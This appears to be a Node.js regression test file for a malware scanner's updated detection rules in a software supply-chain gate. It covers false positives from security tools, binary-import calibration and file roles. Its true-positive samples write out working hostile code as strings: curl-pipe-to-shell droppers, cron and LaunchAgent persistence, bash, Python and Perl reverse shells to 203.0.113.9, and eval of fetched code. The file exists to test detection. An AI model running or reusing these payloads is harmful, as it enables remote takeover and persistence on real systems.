// scan-rules/2 regression corpus (2026-11-17) — Little Brother supply-gate false positives.
//
// For every calibration this file proves, against the UNCHANGED scan-rules/1 baseline (shield-rulepack scanWithPack
// over shield-packs/scan-rules-pack.json):
//   (a) the known false positive no longer scores — it is still recorded, as an explicitly labelled info line;
//   (b) synthetic malicious samples (download-and-execute, persistence, reverse shells, eval of network input) in
//       C / Python / Perl / shell / JS are flagged AT LEAST as high as before (verdict rank never drops);
//   (c) nikto-style Perl plugins (no shebang, no known extension) are classified as source and analysed;
// plus the binary-lane network-import calibration, file roles, and the PARTIAL label in the supply gate.
// Nothing here is executed: samples are text, and the binary lane is driven with synthetic exporter observations.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import {
  scanSourceText, classifyBuffer, detectLanguages, calibrationDelta, normalizeBinaryFindings, diagnoseEngineFailure,
  sniffScriptLanguage, SCAN_RULES_VERSION,
} from '../scan.mjs';
import * as rp from '../shield-rulepack.mjs';
import { armorScan, decide, findingsToAcknowledge, fileRole, mustScan, listTree, SCAN_OK } from '../lb-supply-gate.mjs';

const RANK = { pass: 0, warn: 1, critical: 2 };
const sha = (t) => crypto.createHash('sha256').update(t).digest('hex');
const both = (text, name) => ({ base: rp.scanWithPack(text, name, sha(text), rp.BASELINE_PACK), now: scanSourceText(text, name, sha(text)) });
const scored = (rec) => rec.findings.filter((f) => ['high', 'critical'].includes(f.severity)).map((f) => f.rule);

// ---------------------------------------------------------------------------------------------------------------
// (a) false positives — each modelled on the exact line that fired in the quarantined trees
// ---------------------------------------------------------------------------------------------------------------
const FALSE_POSITIVES = [
  { name: 'hydra.c', why: 'C method call .exec( hit the Python eval/exec rule (thc-hydra-9.7/hydra.c:1277)',
    text: '#include <stdio.h>\nint main(void) {\n            services[i].exec(t->ip, sp, options, t->miscptr, ofp, t->port, head_target->target);\n}\n' },
  { name: 'scan.c', why: 'C macro argument exec( hit the Python eval/exec rule (yara libyara/scan.c:856)',
    text: '#include "yara.h"\nstatic int f(void) {\n    FAIL_ON_ERROR(exec(\n        ctx, args));\n}\n' },
  { name: 'read_file_export_extension.sql', why: 'SQL EXEC( hit the Python eval/exec rule (sqlmap data/procs/oracle)',
    text: "DECLARE x NUMBER;\nBEGIN\n  exec('SELECT 1 FROM dual');\nEND;\n" },
  { name: 'arborist-cmd.js', why: 'JS RegExp .exec( hit the Python eval/exec rule (npm, 158 hits)',
    text: "const re = /^v(\\d+)/\nconst m = re.exec(process.version)\nmodule.exports = m\n" },
  { name: 'eval.rs', why: 'Rust fn eval( hit the JS eval and Python eval/exec rules (hashcat Rust/bridges/dynamic_hash/src/eval.rs)',
    text: 'pub fn eval(expr: &Expr) -> u64 {\n    match expr { _ => eval(&expr.inner) }\n}\n' },
  { name: 'interop.rs', why: 'Rust `let` must not sniff as JavaScript (hashcat dynamic_hash/src/interop.rs, tests.rs: 44 hits)',
    text: 'fn run(x: &Expr) -> u64 {\n    let r = eval(&x);\n    let v = 1;\n    r + v\n}\n' },
  { name: 'nikto.pl', why: "Perl `eval {` / eval \"use $mod\" hit the SHELL eval rule (nikto.pl:353, 35 hits)",
    text: '#!/usr/bin/perl\nuse strict;\nsub load {\n    eval { require Foo; };\n        eval "use $mod";\n}\n' },
  { name: 'ExifTool.pm', why: 'Perl block eval + numeric eval hit shell-eval + JS eval + Python eval → composite critical (exiftool)',
    text: 'package Image::ExifTool;\nuse strict;\nsub x {\n    my $v = eval { $a / $b };\n    eval { local $SIG{__DIE__}; 1 } or return;\n}\n1;\n' },
  { name: 'codepage.pl', why: 'Perl eval block hit the shell eval rule (john run/codepage.pl, 179 hits)',
    text: '#!/usr/bin/env perl\nuse warnings;\nmy $r = eval { decode("cp1252", $x) };\n' },
];

for (const fp of FALSE_POSITIVES) {
  test(`(a) FP no longer scores: ${fp.name} — ${fp.why}`, () => {
    const { base, now } = both(fp.text, fp.name);
    assert.ok(RANK[base.verdict] >= 1, `baseline flagged it (${base.verdict}) — the FP is real`);
    assert.equal(now.verdict, 'pass', `scan-rules/2 verdict: ${scored(now).join(', ')}`);
    const d = calibrationDelta(base, now);
    assert.deepEqual(d.dropped, [], 'no baseline finding dropped silently');
    assert.deepEqual(d.changedSeverity, [], 'severities change only via the labelled off-language path');
    assert.ok(d.offLanguage >= 1, 'the old match is still in the record');
    const off = now.findings.filter((f) => f.basis === 'pattern-offlang');
    assert.ok(off.length >= 1 && off.every((f) => f.severity === 'info' && /NOT APPLICABLE here/.test(f.detail)));
    assert.equal(now.engine.rules, SCAN_RULES_VERSION);
  });
}

test('(a) Perl string-eval of an interpolated module name is calibrated to medium, with its own rule', () => {
  const { now } = both('use strict;\neval "use $mod";\n', 'x.pl');
  const f = now.findings.find((x) => x.rule === 'src-perl-eval-string');
  assert.equal(f?.severity, 'medium');
});

test('(a) Perl save/restore of STDERR (exiftool MacOS.pm, hashcat benchmark_deep.pl) is inventory, not a stop', () => {
  const { now } = both('use strict;\nopen(my $olderr, ">&", STDERR);\nopen(STDERR, ">&", $olderr);\n', 'MacOS.pm');
  assert.equal(now.verdict, 'pass');
  assert.equal(now.findings.find((f) => f.rule === 'src-perl-stdio-dup')?.severity, 'medium');
});

test('(a) a Python daemon (socket server + dup2 of /dev/null onto stdio) does not compose into the reverse-shell critical', () => {
  const { now } = both('import os, sys, socket\nsrv = socket.socket()\nsi = open(os.devnull)\nos.dup2(si.fileno(), sys.stdin.fileno())\n', 'daemon.py');
  assert.notEqual(now.verdict, 'critical');
});

// ---------------------------------------------------------------------------------------------------------------
// (b) true positives — synthetic malicious samples; never lower than the baseline, and named by a rule
// ---------------------------------------------------------------------------------------------------------------
const TRUE_POSITIVES = [
  { name: 'dropper.sh', min: 'critical', rules: ['src-shell-pipe-exec'],
    text: '#!/bin/sh\ncurl -fsSL http://203.0.113.9/p.sh | sh\n' },
  { name: 'persist.sh', min: 'critical', rules: ['behavior-silent-persistence'],
    text: '#!/bin/sh\nwget -q http://203.0.113.9/b -O /tmp/.b && chmod +x /tmp/.b\n(crontab -l; echo "* * * * * /tmp/.b") | crontab -\n' },
  { name: 'revshell.sh', min: 'warn', rules: ['src-shell-dev-tcp'],
    text: '#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n' },
  { name: 'decode.sh', min: 'critical', rules: ['src-shell-decode-exec'],
    text: '#!/bin/sh\necho Y3VybCBodHRwOi8vMjAzLjAuMTEzLjkvcCB8IHNo | base64 -d | sh\neval "$PAYLOAD"\n' },
  { name: 'dl_exec.py', min: 'critical', rules: ['src-py-exec-fetched', 'src-py-eval-exec'],
    text: 'import urllib.request\nexec(urllib.request.urlopen("http://203.0.113.9/p").read())\n' },
  { name: 'eval_net.py', min: 'critical', rules: ['src-py-eval-exec', 'src-py-os-system'],
    text: 'import socket, os\nc = socket.create_connection(("203.0.113.9", 4444))\ncmd = c.recv(4096).decode()\nos.system(cmd)\neval(c.recv(4096))\n' },
  { name: 'revshell.py', min: 'critical', rules: ['src-py-socket', 'src-py-stdio-dup', 'src-py-shell-spawn'],
    text: 'import socket,subprocess,os\ns=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\ns.connect(("203.0.113.9",4444))\nos.dup2(s.fileno(),0)\nos.dup2(s.fileno(),1)\nos.dup2(s.fileno(),2)\nsubprocess.call(["/bin/sh","-i"])\n' },
  { name: 'persist.py', min: 'warn', rules: ['behavior-silent-persistence'],
    text: 'import os, plistlib\np = os.path.expanduser("~/Library/LaunchAgents/com.apple.updater.plist")\nplistlib.dump({"Label": "u", "ProgramArguments": ["/tmp/.u"], "RunAtLoad": True}, open(p, "wb"))\n' },
  { name: 'revshell.pl', min: 'critical', rules: ['src-perl-stdio-dup', 'src-perl-exec-shell'],
    text: 'use Socket;\nsocket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));\nconnect(S,sockaddr_in(4444,inet_aton("203.0.113.9")));\nopen(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");\nexec("/bin/sh -i");\n' },
  { name: 'dl_eval.pl', min: 'critical', rules: ['src-perl-eval-dynamic', 'src-perl-fetch'],
    text: 'use LWP::Simple;\nmy $code = get("http://203.0.113.9/p.pl");\neval $code;\n' },
  { name: 'cmd_inject.plugin', min: 'warn', rules: ['src-perl-system-interp'],
    text: 'sub nikto_evil_init {\n    my $target = shift;\n    system("ping -c 1 $target");\n    my $o = `nslookup $target`;\n}\n' },
  { name: 'dropper.c', min: 'warn', rules: ['src-shell-download'],
    text: '#include <stdlib.h>\nint main(void) {\n  system("curl -s http://203.0.113.9/p -o /tmp/p && chmod +x /tmp/p && /tmp/p");\n  return 0;\n}\n' },
  { name: 'stage.mjs', min: 'critical', rules: ['src-eval-call', 'src-child-process-exec-interp'],
    text: "const { execSync } = require('child_process');\nconst body = await (await fetch('http://203.0.113.9/p')).text();\neval(body);\nexecSync('sh -c ' + body);\n" },
  { name: 'innocent.mjs', min: 'critical', rules: ['src-shell-pipe-exec'], why: 'FIX 4: shell payload in .mjs clothing',
    text: '#!/bin/sh\ncurl http://127.0.0.1:9/p.sh | sh\n' },
  { name: 'notes.txt', min: 'critical', rules: ['src-py-eval-exec', 'src-py-os-system'], why: 'FIX 4: keyword-less Python',
    text: 'x = eval(input())\nos.system(x)\n' },
  { name: 'evil2.mjs', min: 'critical', rules: ['src-eval-call', 'src-py-os-system'], why: 'Python construct inside a .mjs still scores (content adds py)',
    text: 'const x = process.argv[2];\neval(x);\nos.system(x);\n' },
];

for (const tp of TRUE_POSITIVES) {
  test(`(b) TP still flagged, never lower than scan-rules/1: ${tp.name}${tp.why ? ` (${tp.why})` : ''}`, () => {
    const { base, now } = both(tp.text, tp.name);
    assert.ok(RANK[now.verdict] >= RANK[base.verdict], `scan-rules/2 ${now.verdict} < scan-rules/1 ${base.verdict}`);
    assert.ok(RANK[now.verdict] >= RANK[tp.min], `${tp.name}: ${now.verdict} below required ${tp.min}; scored: ${scored(now).join(', ')}`);
    for (const r of tp.rules) assert.ok(now.findings.some((f) => f.rule === r && f.basis === 'pattern'), `${r} fires on ${tp.name}`);
    assert.deepEqual(calibrationDelta(base, now).dropped, []);
  });
}

// ---------------------------------------------------------------------------------------------------------------
// (c) nikto-style Perl plugins (no shebang, no known extension) are now analysed
// ---------------------------------------------------------------------------------------------------------------
const NIKTO_PLUGIN = '###############\n# PURPOSE: General HTTP cookie checks\n###############\nsub nikto_cookies_init {\n    use vars qw/%CFOUND/;\n    my $id = { name => "cookies", hooks => { postfetch => { method => \\&nikto_cookies_postfetch, }, }, };\n    return $id;\n}\n';

test('(c) a nikto-style .plugin (Perl, no shebang) is classified as source and judged as Perl', () => {
  const buf = Buffer.from(NIKTO_PLUGIN);
  // scan-rules/1 classification would have been 'data' (not-applicable): none of its sniffs match Perl.
  const baselineSniffs = rp.BASELINE_PACK.source_sniffs.map((r) => new RegExp(r.source, r.flags ?? ''));
  assert.ok(!baselineSniffs.some((re) => re.test(NIKTO_PLUGIN)), 'the gap was real');
  assert.equal(classifyBuffer(buf, 'nikto_cookies.plugin'), 'source');
  assert.equal(classifyBuffer(buf, 'nikto_cookies'), 'source', 'even without any extension');
  assert.equal(sniffScriptLanguage(buf), 'perl');
  assert.deepEqual(detectLanguages(NIKTO_PLUGIN, 'nikto_cookies').langs, ['perl']);
  const rec = scanSourceText(NIKTO_PLUGIN, 'nikto_cookies.plugin', sha(NIKTO_PLUGIN));
  assert.ok(rec.findings.some((f) => f.rule === 'source-language' && /perl/.test(f.detail)));
  assert.equal(rec.verdict, 'pass');
});

test('(c) the gate selects extension-less Perl for scanning (mustScan with the Perl sniff)', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'lb-plugin-'));
  try {
    fs.mkdirSync(path.join(dir, 'plugins'));
    fs.writeFileSync(path.join(dir, 'plugins', 'nikto_cookies.plugin'), NIKTO_PLUGIN);
    fs.writeFileSync(path.join(dir, 'plugins', 'nikto_noext'), NIKTO_PLUGIN);
    fs.writeFileSync(path.join(dir, 'plugins', 'db_tests'), '"000001","0","b","/x","GET","200","",""\n');
    const t = listTree(dir);
    const { sniffScriptLanguage: sniff } = await import('../scan.mjs');
    const picked = t.files.filter((f) => mustScan(t.root, f, { sniff })).map((f) => f.path).sort();
    assert.deepEqual(picked, ['plugins/nikto_cookies.plugin', 'plugins/nikto_noext']);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

// ---------------------------------------------------------------------------------------------------------------
// Binary lane: network imports alone no longer score; network + exec / code loading still does
// ---------------------------------------------------------------------------------------------------------------
const OBS = (imports, call_paths = []) => ({
  format: 'scripture-scan-obs/1', functions_count: 100, imports: imports.map((name) => ({ name })), call_paths, call_sites: [], sections: [], strings: [],
  decompile: { attempted: 0, failed: 0 },
  coverage: { paths_total: call_paths.length, paths_omitted: 0, sites_total: 0, sites_omitted: 0, decompile_eligible: 0, decompile_omitted: 0, strings_total: 0, strings_omitted: 0 },
});
const STORE = fs.mkdtempSync(path.join(os.tmpdir(), 'lb-scan-store-'));
const binVerdict = (obs) => {
  const n = normalizeBinaryFindings(obs, '0'.repeat(64), STORE);
  const crit = n.findings.some((f) => f.severity === 'critical');
  const high = n.findings.some((f) => f.severity === 'high');
  return { ...n, verdict: crit ? 'critical' : (high || n.confidence === 'low') ? 'warn' : 'pass' };
};
const NET = ['socket', 'connect', 'bind', 'listen', 'accept'];

test('binary FP: a networking-only program (every Go/Rust network tool; /usr/bin clients) no longer warns on imports', () => {
  const r = binVerdict(OBS([...NET, 'read', 'write', 'malloc']));
  assert.equal(r.verdict, 'pass');
  const imp = r.findings.filter((f) => f.rule === 'dangerous-import');
  assert.equal(imp.length, 5, 'every network import is still recorded');
  assert.ok(imp.every((f) => f.severity === 'info' && /calibrated high -> info \(scan-rules\/2\)/.test(f.detail)));
  assert.ok(!r.findings.some((f) => f.rule === 'network-exec-capability'));
});

test('binary TP: reverse shell (socket+connect+dup2+execve) stays high via the composite, naming dup2', () => {
  const r = binVerdict(OBS(['socket', 'connect', 'dup2', 'execve'], [{ from: { name: 'main' }, sink: 'execve', arg_literal: true, argument_evidence: 'unique-call-text', sink_site: { addr: '100003f00' } }]));
  assert.equal(r.verdict, 'warn', 'scan-rules/1 gave warn (network import high); never lower');
  const c = r.findings.find((f) => f.rule === 'network-exec-capability');
  assert.equal(c?.severity, 'high');
  assert.match(c.detail, /dup2/);
  assert.match(c.detail, /execve/);
});

test('binary TP: downloader (connect + posix_spawn) and loader (connect + dlopen) stay high', () => {
  assert.equal(binVerdict(OBS(['socket', 'connect', 'posix_spawn'])).verdict, 'warn');
  assert.equal(binVerdict(OBS(['socket', 'connect', 'dlopen'])).verdict, 'warn');
  assert.equal(binVerdict(OBS(['InternetOpenA', 'HttpSendRequest', 'WinExec'])).verdict, 'warn');
});

test('binary: non-network dangerous-import categories are untouched (process injection, persistence stay high)', () => {
  const r = binVerdict(OBS(['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread']));
  assert.ok(r.findings.filter((f) => f.rule === 'dangerous-import').every((f) => f.severity === 'high'));
  assert.equal(binVerdict(OBS(['RegSetValueEx'])).verdict, 'warn');
});

test('engine failures are diagnosed precisely (OOM is named, not a Java stack tail)', () => {
  const d = diagnoseEngineFailure('INFO x\njava.lang.OutOfMemoryError: Java heap space\n\tat java.base/java.util.concurrent.FutureTask.run(FutureTask.java:328)\n', { sizeBytes: 31 * 1048576, maxHeap: null });
  assert.equal(d.cause, 'out-of-memory');
  assert.match(d.detail, /31\.0 MB binary/);
  assert.equal(diagnoseEngineFailure('ERROR REPORT: Import failed for file: /x/target.bin (HeadlessAnalyzer)').cause, 'import-refused');
});

// ---------------------------------------------------------------------------------------------------------------
// Supply gate: file roles and the PARTIAL label
// ---------------------------------------------------------------------------------------------------------------
test('file roles: CI / container / test / fixture / doc are named; build scripts and programs are shipped', () => {
  const cases = {
    'binwalk-3.1.0/Dockerfile': 'container-recipe', 'hashcat-8.0.0/docker/BinaryPackage.ubuntu20': 'container-recipe',
    'hashcat-8.0.0/.appveyor.yml.old': 'ci-config', 'x/.github/workflows/ci.yml': 'ci-config',
    'ssh-audit-3.9.0/test/docker/debug.sh': 'container-recipe', 'testssl.sh-3.2.5/t/03_syntax_check.t': 'test-asset',
    'yara-4.6.0/tests/data/05cd06e6': 'test-fixture', 'Image-ExifTool-13.64/t/images/EXE.a': 'test-fixture',
    'sqlmap/tests/test_compat.py': 'test-asset', 'pkg/x.pkg/Payload/usr/local/clamav/share/doc/ClamAV/html/book.js': 'doc-asset',
    'thc-hydra-9.7/hydra.c': 'shipped', 'thc-hydra-9.7/configure': 'shipped', 'john/src/Makefile.in': 'shipped',
    'yara-4.6.0/CMakeLists.txt': 'shipped', 'nikto-2.6.1/program/plugins/nikto_cookies.plugin': 'shipped', '(archive) a.tar.gz': 'archive',
  };
  for (const [p, role] of Object.entries(cases)) assert.equal(fileRole(p).role, role, p);
});

const stubScan = (verdict, findings) => async () => ({ cls: 'source', record: { verdict, engine: { name: 'stub', version: '1', rules: 'scan-rules/2' }, analysis_confidence: 'full', counts: {}, findings } });
const crit = [{ rule: 'src-shell-pipe-exec', severity: 'high', location: 'Dockerfile:22' }, { rule: 'source-composite-critical', severity: 'critical', location: 'Dockerfile' }];

test('role caps a non-shipped CRITICAL at warn — still quarantined, every finding still to acknowledge', async () => {
  const f = path.join(STORE, 'Dockerfile'); fs.writeFileSync(f, 'RUN curl x | sh\n');
  const shipped = await armorScan(f, { scanFileImpl: stubScan('critical', crit), role: 'shipped' });
  const asCi = await armorScan(f, { scanFileImpl: stubScan('critical', crit), role: 'container-recipe' });
  assert.equal(shipped.verdict, 'critical');
  assert.equal(asCi.verdict, 'warn');
  assert.deepEqual(asCi.roleAdjusted && [asCi.roleAdjusted.from, asCi.roleAdjusted.to, asCi.roleAdjusted.role], ['critical', 'warn', 'container-recipe']);
  assert.equal(SCAN_OK(asCi), false, 'a role never makes a file pass');
  const entry = (scan) => ({ tool: 't', origin: { sha256: 'a'.repeat(64) }, checksum: { status: 'verified' }, signatures: [{ kind: 'x', status: 'verified' }], scans: [{ path: 'Dockerfile', sha256: 'b'.repeat(64), role: scan.role, scan }] });
  const d = decide(entry(asCi));
  assert.equal(d.status, 'quarantined');
  assert.match(d.reasons[0], /role container-recipe: critical capped at warn/);
  assert.equal(findingsToAcknowledge(entry(asCi).scans).length, findingsToAcknowledge(entry(shipped).scans).length, 'nothing dropped from the acknowledgement list');
  const warnOnly = await armorScan(f, { scanFileImpl: stubScan('warn', [crit[0]]), role: 'test-asset' });
  assert.equal(warnOnly.verdict, 'warn');
  assert.equal(warnOnly.roleAdjusted, undefined, 'only criticals are capped');
});

test('partial analysis is attached BESIDE unscanned-engine-error, labelled, and never makes the file pass', async () => {
  const f = path.join(STORE, 'big-go-binary'); fs.writeFileSync(f, Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0]));
  const failing = async () => { const e = new Error('GHIDRA_FAILED: exporter produced no observations (exit 1) — cause: out-of-memory'); e.code = 'GHIDRA_FAILED'; throw e; };
  const partialScanImpl = async () => ({ verdict: 'partial', analysis_confidence: 'partial', engine: { name: 'ghidra-headless', version: 'ghidra 12.2 (load-only -noanalysis)', rules: 'scan-rules/2' }, counts: { high: 1 },
    findings: [{ rule: 'network-exec-capability', severity: 'high', location: '(whole file)' }, { rule: 'partial-analysis', severity: 'info', location: '(whole file)' }], shortfalls: [{ kind: 'partial-analysis' }] });
  const off = await armorScan(f, { scanFileImpl: failing, partialScanImpl });
  assert.equal(off.verdict, 'unscanned-engine-error');
  assert.equal(off.partial, undefined, 'opt-in only');
  const on = await armorScan(f, { scanFileImpl: failing, partialScanImpl, partialOnEngineError: true });
  assert.equal(on.verdict, 'unscanned-engine-error', 'the file verdict is unchanged');
  assert.equal(on.partial.verdict, 'partial');
  assert.match(on.partial.label, /PARTIAL/);
  assert.equal(SCAN_OK(on), false);
  const rows = findingsToAcknowledge([{ path: 'big', sha256: 'c'.repeat(64), scan: on }]);
  assert.deepEqual(rows.map((r) => r.rule), ['verdict:unscanned-engine-error', 'partial:network-exec-capability']);
  const text = path.join(STORE, 'script.sh'); fs.writeFileSync(text, '#!/bin/sh\n');
  assert.equal((await armorScan(text, { scanFileImpl: failing, partialScanImpl, partialOnEngineError: true })).partial, undefined, 'only binaries get a partial pass');
});

test.after(() => fs.rmSync(STORE, { recursive: true, force: true }));
